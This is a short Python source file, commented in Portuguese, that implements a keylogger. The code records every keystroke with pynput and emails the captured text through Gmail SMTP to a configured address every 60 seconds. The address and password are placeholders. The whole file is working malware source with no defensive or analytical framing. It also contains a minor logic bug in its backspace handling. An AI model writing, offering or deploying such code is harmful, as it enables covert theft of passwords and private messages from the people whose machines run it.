from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import smtplib
from email.message import EmailMessage

log = ""

#Configurações do email
EMAIL_ORIGEM = "XXXXXXXX"
EMAIL_DESTINO = "XXXXXXXXX"
SENHA_EMAIL = "XXXXXXXXX"



def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            # 1. Endereço do servidor
            with smtplib.SMTP("smtp.gmail.com", 587, timeout=10) as server:
                server.starttls()  # Inicia a conexão segura
                # 2. Use a Senha de App aqui (ex: vinda de uma variável de ambiente)
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
                print("E-mail enviado com sucesso!")

        except Exception as e:
            print("Erro ao enviar:", e)

       

        log = ""

    #Agendar o envio a cada 60seg
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass

#Inicia o Keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
